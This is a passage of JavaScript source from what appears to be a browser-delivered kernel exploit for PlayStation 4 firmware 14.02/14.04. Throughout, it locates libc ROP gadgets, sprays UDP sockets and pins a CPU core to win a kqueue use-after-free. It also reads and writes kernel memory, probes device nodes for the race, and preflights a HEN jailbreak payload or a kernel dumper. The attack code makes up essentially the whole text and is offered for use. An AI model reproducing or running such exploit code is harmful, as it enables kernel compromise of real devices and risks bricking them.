    if ((w.hi >>> 0) !== 0) { if (k.write_v(plus(kq, 0xa0), v(w.low, 0))) notes++; }
    else notes++;
  }
  say("[t] note lists emptied on " + notes + " of " + (queues ? queues.length : 0) + " queues");

  let left = countOffRing0(k, room, ofs, devs, dtab);
  if (left === null) {
    left = 0;
    for (let i = 0; i < devs.length; i++) {
      const f = fileOf(devs[i]);
      const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null;
      if (!(cur && same(cur, dtab))) left++;
    }
  }
  if (left === 0 && moved > 0) { say("[t] all " + devs.length + " handles are on the copy"); return true; }
  say("[t] " + left + " handles are still on the original -- the page must not go away");
  return false;
}

export function probeAfterglow(ctx) {
  STATE.ctx = ctx;
  const out = { ok: false, reasons: [] };
  const no = function (why) { out.reasons.push(why); };

  const noStub = seedStubs();
  out.stubs = noStub.length ? ("missing " + noStub.join(",")) : "all resolved";
  if (noStub.length) no("no libkernel stub for syscall " + noStub.join(","));

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) {
    const m = findLibByShape();
    if (m.base) { lib = { base: m.base, at: "gadget shape", count: lib.count, seen: lib.seen }; }
    else say("AG libc: " + m.note + " | entries=" + m.entries
             + " first=[" + m.first.join(" ") + "]");
  }
  const libc = lib.base;
  out.libc = libc ? (text(libc) + " via " + lib.at) : "not found";
  out.modules = lib.count;
  if (!libc) {
    no(lib.note || "libSceLibcInternal is not mapped");
    say("probe: stubs=" + out.stubs + " modules=" + lib.count + " rv=" + lib.rv
        + " seen=[" + lib.seen.join(" ") + "] -- " + out.reasons.join("; "));
    return out;
  }

  let missing = null;
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    if (!sameBytes(rdbuf(plus(libc, GADGETS[name][0]), want.length), want)) { missing = name; break; }
  }
  out.gadgets = missing ? ("missing " + missing) : "all present";
  if (missing) no("gadget " + missing + " is missing -- different libc build");

  let dirty = 0;
  for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
    if (rd4(plus(libc, HOST.free + off)) !== 0) dirty++;
  }
  out.tail = (HOST.last - HOST.free) + " bytes, " + dirty + " dwords non zero";
  if (dirty) no("the spare room behind libc is occupied");

  let node = null;
  for (let i = 0; i < PROBE_NODES.length; i++) {
    const fd = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
    if (fd >= 0) { node = PROBE_NODES[i]; break; }
  }
  out.probeNode = node;
  if (!node) no("no usable device node for the probe descriptor");

  const held = [];
  if (!_is1404) {
    
    for (let i = 0; i < 20; i++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd < 0) break;
      held.push(fd);
    }
    out.apm = held.length ? (held.length + " clones held") : ("refused, errno " + host().errno());
    if (!held.length) no("/dev/dipsw cannot be opened in this sandbox");
  } else {
    
    out.apm = "skipped (14.04 pipe-based path)";
    say("[probe] 14.04: skipping dipsw clone-hold check — pipe+dup UAF path");
  }

  
  let multiOpen = 0;
  const multiTemps = [];
  if (!_is1404) {
    for (let u = 0; u < 4; u++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd >= 0) { multiOpen++; multiTemps.push(fd); }
      else break;
    }
    for (let i = 0; i < multiTemps.length; i++) sc(S.close, multiTemps[i]);
  } else {
    multiOpen = 4; 
  }
  out.units = multiOpen;
  out.unitList = multiOpen >= 3 ? ("base-path x" + multiOpen) : ("only " + multiOpen);
  out.unitRefused = multiOpen >= 3 ? "-" : ("multi-open failed at " + multiOpen);
  if (multiOpen < 3) no("only " + multiOpen + " simultaneous dipsw opens (need 3+)");

  const pin = pinCore();
  out.pin = pin.ok ? ("core " + pin.core + " of [" + pin.allowed + "]") : ("FAILED: " + pin.note);
  if (!pin.ok) no("cannot pin to a cpu: " + pin.note);

  const socks = [];
  for (let i = 0; i < TUNE.sprays; i++) {
    const fd = sc(S.socket, 2, 2, 0).i32;
    if (fd < 0) break;
    socks.push(fd);
  }
  out.udp = socks.length;

  if (socks.length) {
    const body = alloc(TUNE.object); body.u8.fill(0);
    const req = alloc(40);
    req.dv.setUint32(0, 1, true);
    pokeAt(req, 8, alloc(16).at);
    req.dv.setUint32(16, 16, true);
    pokeAt(req, 24, body.at);
    req.dv.setUint32(32, TUNE.object, true);
    const stub = stubFor(S.setsockopt);
    const nb = (host().prepareMany && host().runPrepared && stub) ? (STATE.batch || TUNE.batch) : 0;
    let t0, t1;
    if (nb) {
      const calls = [];
      for (let i = 0; i < socks.length; i++) calls.push([stub, [socks[i], 17, 128, req.at, 40]]);
      const fertig = [];
      for (let i = 0; i < calls.length; i += nb) {
        try { fertig.push(host().prepareMany(calls.slice(i, i + nb))); }
        catch (e) { fertig.length = 0; break; }
      }
      if (fertig.length) {
        host().runPrepared(fertig[0]);
        t0 = performance.now();
        for (let i = 0; i < fertig.length; i++) host().runPrepared(fertig[i]);
        t1 = performance.now();
        out.window = (t1 - t0).toFixed(2) + " ms in " + fertig.length + " entries";
      }
    }
    if (out.window === undefined) {
      t0 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      for (let i = 0; i < socks.length; i++) sc(S.setsockopt, socks[i], 17, 128, req.at, 40);
      t1 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      out.window = (t1 - t0).toFixed(1) + " ms, one entry each (no batching)";
    }
  } else out.window = "not measured";

  for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);
  if (socks.length < TUNE.sprays) {
    no("only " + socks.length + " udp sockets, " + TUNE.sprays + " is a hard floor");
  }

  out.ok = out.reasons.length === 0;
  say("probe libc   " + out.libc);
  say("probe gadget " + out.gadgets + ", tail " + out.tail);
  say("probe apm    " + out.apm + ", node " + out.probeNode);
  say("probe units  " + out.units + " open: " + out.unitList);
  say("probe refused " + out.unitRefused);
  say("probe pin    " + out.pin);
  say("probe window " + out.window);
  say("probe UDP    " + out.udp + " of " + TUNE.sprays + " needed");
  say("probe SHOTS  " + out.units + " units, a run needs 3");
  if (out.ok) say("probe VERDICT usable");
  else for (let i = 0; i < out.reasons.length; i++) say("probe BLOCKED " + out.reasons[i]);
  return out;
}

// Route lab: enumerate candidate devices, test open modes, kqueue READ/WRITE
// filter support and multi-open, print a table, and emit ready-to-paste URLs.
// Safe by design: every kqueue is closed (disarming its knote) before the
// device fd is closed, so this never triggers a close-free UAF.
export function routeLab(ctx) {
  STATE.ctx = ctx;
  const pad = function (s, n) { s = String(s); while (s.length < n) s += " "; return s; };
  const ua = navigator.userAgent || "";
  const is1404 = /PlayStation\s+4[\/ ]14\.04(?![0-9])/i.test(ua);

  say("=== ROUTE LAB (afterglow) ===");
  say("[lab] fw=" + (is1404 ? "14.04" : (ua.match(/PlayStation\s+4[\/ ](\d+\.\d+)/) || ["", "unknown"])[1])
      + "  candidates=" + PROBE_DEVS.length);

  const missing = seedStubs();
  if (missing.length) {
    say("[lab] no libkernel stub for syscall " + missing.join(",") + " -- cannot probe");
    return { ok: false, reason: "stubs", missing: missing };
  }

  const openDev = function (path) {
    let fd = sc(S.open, cstr(path).at, 0).i32;   // O_RDONLY
    let mode = "ro";
    if (fd < 0) { fd = sc(S.open, cstr(path).at, 2).i32; mode = "rw"; } // O_RDWR
    return { fd: fd, mode: mode };
  };

  const kqArm = function (fd, filt) {
    const q = sc(S.kqueue).i32;
    if (q < 0) return { rv: -99, err: host().errno() };
    const ev = alloc(32);
    ev.dv.setUint32(0, fd >>> 0, true);
    ev.dv.setUint32(4, 0, true);
    ev.dv.setUint16(8, filt & 0xFFFF, true);  // EVFILT_READ / EVFILT_WRITE
    ev.dv.setUint16(10, 0x0001, true);        // EV_ADD
    ev.dv.setUint32(12, 0, true);
    ev.u8.fill(0, 16, 32);
    const rv = sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
    const err = host().errno();
    sc(S.close, q);                            // disarm before caller closes fd
    return { rv: rv, err: err };
  };

  // ---- kernel-queue transport probe -------------------------------------
  // The device table says which cdevs exist. This answers the other half:
  // does kevent() register a filter on a pipe/socket at all in this sandbox?
  // If every transport fails, the pipe fallback cannot arm and the kqueue
  // route is dead on this firmware. Still safe: every kqueue is closed.
  const transport = function (label, fd, filt) {
    const r = kqArm(fd, filt);
    const ok = r.rv === 0;
    say("[lab] " + pad(label, 28) + "kq=" + (ok ? "OK" : "FAIL")
        + " rv=" + r.rv + " e=" + r.err);
    return ok;
  };
  say("[lab] --- transport probe (kevent on pipe/socket) ---");
  {
    const pb = alloc(8);
    if (sc(S.pipe, pb.at).i32 === 0) {
      const prd = pb.dv.getInt32(0, true), pwr = pb.dv.getInt32(4, true);
      const okR = transport("pipe read-end", prd, 0xFFFF);
      const okW = transport("pipe write-end", pwr, 0xFFFE);
      sc(S.close, prd); sc(S.close, pwr);
      say("[lab] PIPE ROUTE " + ((okR || okW) ? "POSSIBLE" : "DEAD")
          + " (read=" + (okR ? "ok" : "no") + " write=" + (okW ? "ok" : "no") + ")");
    } else {
      say("[lab] pipe() FAILED e=" + host().errno());
    }
  }
  {
    const sfd = sc(S.socket, 2, 2, 0).i32;
    if (sfd >= 0) {
      transport("socket UDP read", sfd, 0xFFFF);
      transport("socket UDP write", sfd, 0xFFFE);
      sc(S.close, sfd);
    } else {
      say("[lab] socket(UDP) FAILED e=" + host().errno());
    }
  }
  {
    const spb = alloc(8);
    if (sc(S.socketpair, 1, 1, 0, spb.at).i32 === 0) {
      const s0 = spb.dv.getInt32(0, true), s1 = spb.dv.getInt32(4, true);
      transport("socketpair read", s0, 0xFFFF);
      transport("socketpair write", s0, 0xFFFE);
      sc(S.close, s0); sc(S.close, s1);
    } else {
      say("[lab] socketpair(UNIX) FAILED e=" + host().errno());
    }
  }

  const results = [];
  for (let i = 0; i < PROBE_DEVS.length; i++) {
    const path = PROBE_DEVS[i];
    const o = openDev(path);
    if (o.fd < 0) {
      say("[lab] " + pad(path, 26) + "open=NO e=" + host().errno());
      continue;
    }
    const rd = kqArm(o.fd, 0xFFFF);
    const wr = kqArm(o.fd, 0xFFFE);
    const extras = [];
    for (let m = 0; m < 3; m++) {
      const e = openDev(path);
      if (e.fd >= 0) extras.push(e.fd); else break;
    }
    const multi = extras.length + 1;
    for (let m = 0; m < extras.length; m++) sc(S.close, extras[m]);
    sc(S.close, o.fd);

    const rec = { path: path, mode: o.mode, rd: rd.rv, wr: wr.rv, multi: multi };
    results.push(rec);
    const hit = (rd.rv === 0 || wr.rv === 0) && multi >= 2;
    say("[lab] " + pad(path, 26)
        + "RD=" + (rd.rv === 0 ? "OK" : "no") + "(" + rd.rv + ")"
        + " WR=" + (wr.rv === 0 ? "OK" : "no") + "(" + wr.rv + ")"
        + " multi=" + multi + " " + o.mode
        + (hit ? "  *** CANDIDATE ***" : ""));
  }

  const cands = [];
  for (let i = 0; i < results.length; i++) {
    const r = results[i];
    if ((r.rd === 0 || r.wr === 0) && r.multi >= 2) cands.push(r);
  }

  say("=== LAB SUMMARY ===");
  if (!cands.length) {
    say("[lab] no kqueue + multi-open device found on this firmware.");
    say("[lab] fall back with  ?afterglow=run&route=pipe  (or share this table).");
  } else {
    say("[lab] " + cands.length + " candidate(s) -- pin one with:");
    for (let i = 0; i < cands.length; i++) {
      const r = cands[i];
      const filt = (r.rd === 0) ? "read" : "write";
      say("[lab]   ?afterglow=run&route=dev&dev=" + r.path + "&filt=" + filt);
    }
  }
  say("[lab] pipe route  ->  ?afterglow=run&route=pipe");
  say("=== ROUTE LAB DONE ===");
  return { ok: cands.length > 0, candidates: cands, results: results };
}

// DCE / kevent filter probe (read-only). This answers the one question the
// dce lane depends on: does /dev/dce's fo_kqfilter accept a private filter on
// this firmware, and which id? The Hx1400 port hard-codes -18, but private
// filters are numbered in registration order, so 14.04 may have moved it.
//
// Safety: every kqueue is closed (which disarms/removes any knote it may have
// added) BEFORE the dce fd is closed, so this cannot trigger a close-free UAF.
// It writes no kernel byte and patches no text.
export function dceProbe(ctx) {
  STATE.ctx = ctx;
  const out = { ok: false, dce: -1, hits: [], tested: 0, rows: [], tag: {} };
  const missing = seedStubs();
  if (missing.length) {
    say("[dce] no libkernel stub for syscall " + missing.join(",") + " -- cannot probe");
    out.reason = "stubs";
    return out;
  }

  // armOne(filt, lo, hi, data): fresh kqueue, one EV_ADD, close kqueue.
  // ident is the full 64-bit (hi:lo) so we can pass a magic tag.
  const armOne = function (filt, lo, hi, data) {
    const q = sc(S.kqueue).i32;
    if (q < 0) return { rv: -99, err: host().errno() };
    const ev = alloc(64);
    ev.u8.fill(0);
    ev.dv.setUint32(0, lo >>> 0, true);    // ident low 32
    ev.dv.setUint32(4, hi >>> 0, true);    // ident high 32
    ev.dv.setInt16(8, filt, true);         // filter id
    ev.dv.setUint16(10, 0x0001, true);     // EV_ADD
    ev.dv.setUint32(16, data >>> 0, true); // data (same as the Hx plant)
    const rv = sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
    const err = host().errno();
    sc(S.close, q);                        // close first: detach is symmetric
    return { rv: rv, err: err };
  };

  // -13 attach (0x50e090): the "tagged ident" test is `ident & 0x0000f00000000000`,
  // i.e. bits 44-47 (NOT 48-51). If that nibble is zero, ident is treated as an
  // fd/pointer and acquire() runs (tag=ident>>48, chan=(ident>>40)&0xff). If the
  // nibble is nonzero, ident>>48 is a magic tag: an accepted tag looks up the dce
  // softc by pid and knlist_add()s the knote (EINVAL if no softc); an unaccepted
  // tag returns 0 with no knlist_add. So set the marker nibble (<<44) AND the tag
  // (<<48):
  //   marker+tag51, no /dev/dce  -> -1 / 22   (tag path, softc miss)
  //   marker+tag52               ->  0        (tag path, tag not in set) <- proves tag path
  //   marker+tag51, /dev/dce open->  0        (tag path, softc found, knlist_add)
  //   marker+tag07, /dev/dce open->  0        (second accepted tag set)
  // A tag with no marker takes acquire() instead (control).
  const MARK = 0x1000;                                          // bit 44 => bits 44-47 != 0
  const TAG_LO = 0x00000000, TAG_HI = 0x00510000 | MARK;        // 0x00511000.., tag 0x51
  const BAD_LO = 0x00000000, BAD_HI = 0x00520000 | MARK;        // 0x00521000.., tag 0x52 (invalid)
  const TAG7_LO = 0x00000000, TAG7_HI = 0x00070000 | MARK;      // 0x00071000.., tag 0x07
  const NOMARK_LO = 0x00000000, NOMARK_HI = 0x00510000;         // tag 0x51, no marker -> acquire

  say("[dce] --- tag-ident branch (filter -13) ---");
  let r = armOne(-13, TAG_LO, TAG_HI, 90);
  out.tag.nodce = { rv: r.rv, err: r.err };
  say("[dce] KV-TAG-NODCE filter -13 ident=0x0051+m rc=" + r.rv
      + " e=" + r.err + "  (expect rc=-1 e=22: tag path, no softc)");

  r = armOne(-13, BAD_LO, BAD_HI, 90);
  out.tag.badtag = { rv: r.rv, err: r.err };
  say("[dce] KV-BADTAG   filter -13 ident=0x0052+m rc=" + r.rv
      + " e=" + r.err + "  (expect rc=0: tag path, tag not in set)");

  r = armOne(-13, NOMARK_LO, NOMARK_HI, 90);
  out.tag.nomark = { rv: r.rv, err: r.err };
  say("[dce] KV-NOMARK   filter -13 ident=0x0051(no marker) rc=" + r.rv
      + " e=" + r.err + "  (control: acquire path, not the tag path)");

  let dce = sc(S.open, cstr("/dev/dce").at, 2).i32;     // O_RDWR, as Hx1400 does
  let dceMode = "rw";
  if (dce < 0) { dce = sc(S.open, cstr("/dev/dce").at, 0).i32; dceMode = "ro"; }
  out.dce = dce;
  if (dce < 0) {
    say("[dce] /dev/dce open failed (ro+rw) errno=" + host().errno()
        + " -- tag-DCE test skipped");
    out.reason = "open";
    return out;
  }
  out.dceMode = dceMode;
  say("[dce] /dev/dce fd=" + dce + " mode=" + dceMode + "  (read-only probe; no kernel write)");

  r = armOne(-13, TAG_LO, TAG_HI, 90);
  out.tag.dce = { rv: r.rv, err: r.err };
  say("[dce] KV-TAG-DCE   filter -13 ident=0x0051+m rc=" + r.rv
      + " e=" + r.err + "  (expect rc=0: softc found, knlist_add)");

  r = armOne(-13, TAG7_LO, TAG7_HI, 90);
  out.tag.dce7 = { rv: r.rv, err: r.err };
  say("[dce] KV-TAG-DCE7  filter -13 ident=0x0007+m rc=" + r.rv
      + " e=" + r.err + "  (expect rc=0: tag 7 accepted)");

  if (out.tag.badtag.rv === 0 && out.tag.dce.rv === 0) {
    out.ok = true;
    out.tagConfirmed = true;
    say("[dce] TAG-BRANCH CONFIRMED -- -13 attach reaches dcepriv+0x40 knlist_add via marker+tag ident");
  } else {
    say("[dce] TAG-BRANCH NOT CONFIRMED -- see KV-* lines");
  }

  // informational: small-ident (fd) sweep, unchanged from the earlier probe
  const seen = {};
  const run = function (filt, why) {
    if (seen[filt]) return;
    seen[filt] = true;
    const rr = armOne(filt, dce >>> 0, 0, 90);
    out.tested++;
    out.rows.push({ filt: filt, rv: rr.rv, err: rr.err });
    if (rr.rv === 0) out.hits.push(filt);
    say("[dce] filter " + filt
        + " rc=" + rr.rv + (rr.rv !== 0 ? " e=" + rr.err : " ACCEPTED")
        + (why ? "  (" + why + ")" : ""));
  };
  say("[dce] --- named filter ids (fd ident) ---");
  const named = [-18, -13, -17, -19, -16, -20, -21, -22, -23];
  for (let i = 0; i < named.length; i++) {
    run(named[i], i === 0 ? "Hx1400 default" : (i === 1 ? "EVFILT_EMPTY" : ""));
  }
  say("[dce] --- dynamic sweep -12..-47 ---");
  for (let f = -12; f >= -47; f--) run(f, "");

  say("[dce] tested=" + out.tested + " accepted="
      + (out.hits.length ? out.hits.join(",") : "none"));
  sc(S.close, dce);
  return out;
}

async function attempt(ctx, opts) {
  STATE.ctx = ctx;
  opts = opts || {};
  STATE.retry = false;
  const ua = navigator.userAgent || "";
  const is1402 = /PlayStation\s+4[\/ ]14\.02(?![0-9])/i.test(ua);
  const is1404 = /PlayStation\s+4[\/ ]14\.04(?![0-9])/i.test(ua);
  _is1404 = is1404; 

  // ?payload=kdump (or ?mode=dump) loads Eversion's kernel dumper instead of HEN.
  const wantDump = !!(
    ctx.params &&
    (ctx.params.get("payload") === "kdump" || ctx.params.get("mode") === "dump")
  );

  // ---- route config: ?route=auto|dev|pipe  ?dev=/dev/x  ?filt=read|write ----
  _routeCfg = String(cfg("route", "auto")).toLowerCase();
  const _devCfg = String(cfg("dev", ""));
  _forceDev = _devCfg ? _devCfg : null;
  _kqFilter = (String(cfg("filt", "read")).toLowerCase() === "write") ? 0xFFFE : 0xFFFF;
  if (_routeCfg === "dev" && !_forceDev) {
    say("[route] route=dev needs dev=/dev/...; using auto scan");
    _routeCfg = "auto";
  }
  if (_routeCfg === "pipe") {
    _kqDevice = null;
    say("[route] forced PIPE fallback (route=pipe)");
  } else if (_forceDev) {
    _kqDevice = _forceDev;
    say("[route] forced DEVICE " + _forceDev + " filt=" + (_kqFilter === 0xFFFF ? "read" : "write"));
  } else {
    say("[route] auto scan  filt=" + (_kqFilter === 0xFFFF ? "read" : "write"));
  }

  if (is1404) {
    say("Akatsuki KERNEL PORT v4: FW 14.04 — K offsets + PATCHES + BOOTSTRAP from afterglow-web (VERIFIED), swap_rbp=0x0a81418");
    Object.assign(K, K_1404);
    BOOTSTRAP = BOOTSTRAP_1404;
  } else if (is1402) {
    say("Akatsuki KERNEL PORT v3: HEN184 FW 14.02; clean-kernel 15-site byte guard");
  } else {
    say("[preflight] Unsupported user agent; refusing to run exploit");
    return false;
  }
  
  const henBin = is1404 ? "hen1404.bin" : "hen1402_184.bin";
  let preflightHen = await fetchBytes(henBin, "preflight");
  if (is1404 && (!preflightHen || !preflightHen.length)) {
    say("[preflight] hen1404.bin not found, falling back to hen1402_184.bin on 14.04 hw");
    preflightHen = await fetchBytes("hen1402_184.bin", "preflight");
  }
  if (!preflightHen || !preflightHen.length) {
    say("[preflight] HEN bin missing (tried " + henBin + "); no kernel operations performed");
    return false;
  }
  if (!is1404 && preflightHen.length !== 764096) {
    say("[preflight] hen1402_184.bin wrong size " + preflightHen.length + " (expected 764096); no kernel operations performed");
    return false;
  }
  if (preflightHen[0] !== 0xE9) {
    say("[preflight] HEN bin does not start with jmp (0xE9); not a raw payload, refusing");
    return false;
  }
  say("[preflight] HEN bin OK (" + preflightHen.length + " bytes, " + henBin + ")");

  const missing = seedStubs();
  if (missing.length) {
    say("  no libkernel stub for syscall " + missing.join(",") + " -- stopping here");
    return false;
  }

  const pin = pinCore();
  if (!pin.ok) {
    say("  cpu pin failed (" + pin.note + ") -- refusing to go on.");
    say("  Unpinned, the free and the refill land in different per cpu buckets,");
    say("  the hole is filled by somebody else, and ring 0 continues on that");
    say("  stranger's stack pointer. That is a dead console, not a bad run.");
    return false;
  }
  say("  pinned to core " + pin.core + " of [" + pin.allowed + "]");

  {
    const m0 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
    if (m0.i32 !== -1 && sc(S.mprotect, v(m0.lo, m0.hi), 0x4000, 7).i32 === 0) {
      say("  this kernel is already open -- a run has succeeded on this boot.");
      say("  Not firing again; reboot the console for a fresh one.");
      return false;
    }
  }

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) lib = findLibByShape();
  const libc = lib.base;
  if (!libc) { say("  " + (lib.note || "libc is not mapped")); return false; }

  const gad = {};
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    const at = plus(libc, GADGETS[name][0]);
    if (!sameBytes(rdbuf(at, want.length), want)) {
      say("  gadget " + name + " is missing -- this is not the libc build we know");
      return false;
    }
    gad[name] = at;
  }

  
  {
    const cloneFd0 = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
    const cloneFd1 = cloneFd0 < 0 ? sc(S.open, cstr("/dev/dipsw").at, 2).i32 : cloneFd0;
    const cloneOk  = cloneFd1 >= 0;
    if (cloneOk) sc(S.close, cloneFd1);
    
    let multiCount = 0;
    const multiTemps2 = [];
    for (let u = 0; u < 4; u++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd >= 0) { multiCount++; multiTemps2.push(fd); } else break;
    }
    for (let i = 0; i < multiTemps2.length; i++) sc(S.close, multiTemps2[i]);
    
    let kqOk = false;
    if (cloneOk) {
      const probeFd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (probeFd >= 0) {
        const probeQ = sc(S.kqueue).i32;
        if (probeQ >= 0) {
          const kev = alloc(32);
          kev.dv.setUint32(0, probeFd >>> 0, true);
          kev.dv.setUint32(4, 0, true);
          kev.dv.setUint16(8, _kqFilter & 0xFFFF, true);       
          kev.dv.setUint16(10, 0x0001, true);       
          kev.dv.setUint32(12, 0, true);
          kev.u8.fill(0, 16, 32);
          const armRv = sc(S.kevent, probeQ, kev.at, 1, 0, 0, 0).i32;
          kqOk = (armRv === 0);
          say("[preflight] dipsw kqueue EVFILT_READ: " + (kqOk ? "ok" : "FAILED rv=" + armRv + " errno=" + host().errno()));
          sc(S.close, probeQ);
        }
        sc(S.close, probeFd);
      }
    }

    // Forced device (route=dev&dev=...): verify it honours the chosen filter.
    let forcedOk = false;
    if (_forceDev && _routeCfg !== "pipe") {
      const ffd0 = sc(S.open, cstr(_forceDev).at, 0).i32;
      const ffd = ffd0 < 0 ? sc(S.open, cstr(_forceDev).at, 2).i32 : ffd0;
      if (ffd < 0) {
        say("[route] forced device " + _forceDev + " open FAILED e=" + host().errno() + " -- auto scan");
        _forceDev = null; _kqDevice = null;
      } else {
        const fq = sc(S.kqueue).i32;
        let frv = -99, ferr = 0;
        if (fq >= 0) {
          const fe = alloc(32);
          fe.dv.setUint32(0, ffd >>> 0, true);
          fe.dv.setUint32(4, 0, true);
          fe.dv.setUint16(8, _kqFilter & 0xFFFF, true);
          fe.dv.setUint16(10, 0x0001, true);
          fe.dv.setUint32(12, 0, true);
          fe.u8.fill(0, 16, 32);
          frv = sc(S.kevent, fq, fe.at, 1, 0, 0, 0).i32;
          ferr = host().errno();
          sc(S.close, fq);
        }
        if (frv === 0) {
          _kqDevice = _forceDev;
          forcedOk = true;
          say("[route] forced device " + _forceDev + " kqfilter="
              + (_kqFilter === 0xFFFF ? "READ" : "WRITE") + " OK -- pinned");
        } else {
          say("[route] forced device " + _forceDev + " kqfilter FAILED rv=" + frv
              + " e=" + ferr + " -- auto scan");
          _forceDev = null; _kqDevice = null;
        }
        sc(S.close, ffd);
      }
    }

    if (!kqOk && _routeCfg !== "pipe" && !forcedOk) {
      say("[preflight] dipsw has no kqueue support — running expanded probe ...");

      
      const kqTest = function (fd, filt) {
        const tq = sc(S.kqueue).i32;
        if (tq < 0) return -99;
        const te = alloc(32);
        te.dv.setUint32(0, fd >>> 0, true);
        te.dv.setUint32(4, 0, true);
        te.dv.setUint16(8, filt & 0xFFFF, true);  
        te.dv.setUint16(10, 0x0001, true);         
        te.dv.setUint32(12, 0, true);
        te.u8.fill(0, 16, 32);
        const rv = sc(S.kevent, tq, te.at, 1, 0, 0, 0).i32;
        sc(S.close, tq);
        return rv;
      };

      
      {
        const pbuf = alloc(8);
        const prv = sc(S.pipe, pbuf.at).i32;
        if (prv === 0) {
          const prd = pbuf.dv.getInt32(0, true);
          const pwr = pbuf.dv.getInt32(4, true);
          const rdRv = kqTest(prd, 0xFFFF);   
          const wrRv = kqTest(pwr, 0xFFFE);   
          say("[kq-probe] pipe read-end kqueue READ=" + (rdRv === 0 ? "OK" : "FAIL rv=" + rdRv)
              + "  write-end WRITE=" + (wrRv === 0 ? "OK" : "FAIL rv=" + wrRv));
          sc(S.close, prd); sc(S.close, pwr);
        } else {
          say("[kq-probe] pipe() FAILED rv=" + prv + " errno=" + host().errno());
        }
      }

      
      {
        const sfd = sc(S.socket, 2, 2, 0).i32;  
        if (sfd >= 0) {
          const srdRv = kqTest(sfd, 0xFFFF);
          const swrRv = kqTest(sfd, 0xFFFE);
          say("[kq-probe] socket(UDP) READ=" + (srdRv === 0 ? "OK" : "FAIL rv=" + srdRv)
              + "  WRITE=" + (swrRv === 0 ? "OK" : "FAIL rv=" + swrRv));
          sc(S.close, sfd);
        }
        const tfd = sc(S.socket, 2, 1, 0).i32;  
        if (tfd >= 0) {
          const trdRv = kqTest(tfd, 0xFFFF);
          const twrRv = kqTest(tfd, 0xFFFE);
          say("[kq-probe] socket(TCP) READ=" + (trdRv === 0 ? "OK" : "FAIL rv=" + trdRv)
              + "  WRITE=" + (twrRv === 0 ? "OK" : "FAIL rv=" + twrRv));
          sc(S.close, tfd);
        }
      }

      
      {
        const spbuf = alloc(8);
        const sprv = sc(S.socketpair, 1, 1, 0, spbuf.at).i32;  
        if (sprv === 0) {
          const sp0 = spbuf.dv.getInt32(0, true);
          const sp1 = spbuf.dv.getInt32(4, true);
          const sp0r = kqTest(sp0, 0xFFFF);
          const sp0w = kqTest(sp0, 0xFFFE);
          say("[kq-probe] socketpair(UNIX) fd0 READ=" + (sp0r === 0 ? "OK" : "FAIL")
              + " WRITE=" + (sp0w === 0 ? "OK" : "FAIL"));
          sc(S.close, sp0); sc(S.close, sp1);
        } else {
          say("[kq-probe] socketpair() FAILED rv=" + sprv + " errno=" + host().errno());
        }
      }

      
      const kqCandidates = [
        "/dev/apm", "/dev/notification0", "/dev/notification1",
        "/dev/random", "/dev/urandom", "/dev/null", "/dev/zero", "/dev/rng",
        "/dev/crypto", "/dev/dce", "/dev/hdmi", "/dev/camera",
        "/dev/dmem0", "/dev/dmem1", "/dev/dmem2", "/dev/gc",
        "/dev/ajm", "/dev/av_control", "/dev/icc_power", "/dev/icc_configuration",
        "/dev/sbl_srv", "/dev/mbus_kmod", "/dev/console", "/dev/tty",
        "/dev/ptmx", "/dev/bpf", "/dev/bpf0",
        "/dev/hmd_cmd", "/dev/hmd_snsr", "/dev/uart_icc",
        "/dev/nvhost-ctrl", "/dev/syscon", "/dev/acpi",
        "/dev/pfskey", "/dev/srtc", "/dev/bluetooth",
        "/dev/notification_server", "/dev/aout0", "/dev/aout1",
        "/dev/mixer0", "/dev/dsp0", "/dev/cd0",
        
        "/dev/zlib", "/dev/luke", "/dev/bt", "/dev/mbus",
        "/dev/mbus_av", "/dev/ctrlp", "/dev/auditpipe",
        "/dev/evtr", "/dev/mpath", "/dev/cayman",
      ];
      for (let ci = 0; ci < kqCandidates.length; ci++) {
        const cpath = kqCandidates[ci];
        const cfd = sc(S.open, cstr(cpath).at, 0).i32;
        const cfd2 = cfd < 0 ? sc(S.open, cstr(cpath).at, 2).i32 : cfd;
        if (cfd2 < 0) { say("[kq-probe] " + cpath + " open=NO e=" + host().errno()); continue; }
        const rr = kqTest(cfd2, 0xFFFF);  
        const wr = kqTest(cfd2, 0xFFFE);  
        const tag = (rr === 0 ? "RD=OK" : "RD=NO") + " " + (wr === 0 ? "WR=OK" : "WR=NO");
        if (rr === 0 || wr === 0) {
          
          const extras = [];
          for (let mi = 0; mi < 4; mi++) {
            const mfd = sc(S.open, cstr(cpath).at, 0).i32;
            if (mfd >= 0) extras.push(mfd); else break;
          }
          say("[kq-probe] " + cpath + " " + tag + " multi=" + (extras.length + 1) + " *** HIT ***");
          for (let mi = 0; mi < extras.length; mi++) sc(S.close, extras[mi]);
          
          const primary = (_kqFilter === 0xFFFF) ? rr : wr;
          if (!_kqDevice && primary === 0 && extras.length >= 1) {
            _kqDevice = cpath;
            say("[kq-probe] >>> selected " + cpath + " as UAF device ("
                + (_kqFilter === 0xFFFF ? "READ" : "WRITE") + " + multi-open)");
          }
        } else {
          say("[kq-probe] " + cpath + " " + tag);
        }
        sc(S.close, cfd2);
      }
    }

    say("[preflight] dipsw clone=" + (cloneOk ? "ok" : ("REFUSED errno=" + host().errno()))
        + " rdwr=" + (cloneFd0 < 0 && cloneFd1 >= 0 ? "needed" : "not-needed")
        + " multi-open=" + multiCount + "/4"
        + " kqueue=" + (kqOk ? "ok" : "UNSUPPORTED")
        + " route=" + _routeCfg
        + " filt=" + (_kqFilter === 0xFFFF ? "read" : "write")
        + (_kqDevice ? " device=" + _kqDevice : ""));
